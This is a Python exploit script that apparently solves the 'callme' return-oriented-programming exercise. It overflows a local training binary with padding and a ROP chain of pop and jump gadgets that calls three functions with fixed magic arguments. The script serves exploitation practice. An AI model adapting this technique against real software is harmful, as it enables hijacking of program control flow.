import subprocess

proc = subprocess.Popen(['./callme'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
print(proc.stdout.read1().decode())

print(f'sudo gdb ./callme --ex \'attach {proc.pid}\' --ex \'b *0x4008f1\' --ex \'layout asm\' --ex \'layout regs\'')
input("t:")

def long(v):
    return v.to_bytes(length=8, byteorder='little')

def call_3_arg(address, arg1, arg2, arg3):
    # pop rdi pop rsi pop rdx ret
    call_payload = long(0x40093c)
    call_payload += long(arg1) # RDI
    call_payload += long(arg2) # RSI
    call_payload += long(arg3) # RDX

    # 0x4007c8 : pop rbp ; ret
    call_payload += (0x4007c8).to_bytes(length=8, byteorder='little')
    call_payload += (address).to_bytes(length=8, byteorder='little')

    #0x0400b5b : jmp qword ptr [rbp]
    call_payload += (0x0400b5b).to_bytes(length=8, byteorder='little') 
    return call_payload

# pop rdi ; pop rsi ; pop rdx ; ret
payload = b'A' * 40
payload += call_3_arg(0x601040, 0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)
payload += call_3_arg(0x601050, 0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)
payload += call_3_arg(0x601028, 0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)


proc.stdin.write(payload)
proc.stdin.flush()

for line in proc.stdout:
    print(line.decode())

status = proc.wait()
proc.stdin.close()

print(status)

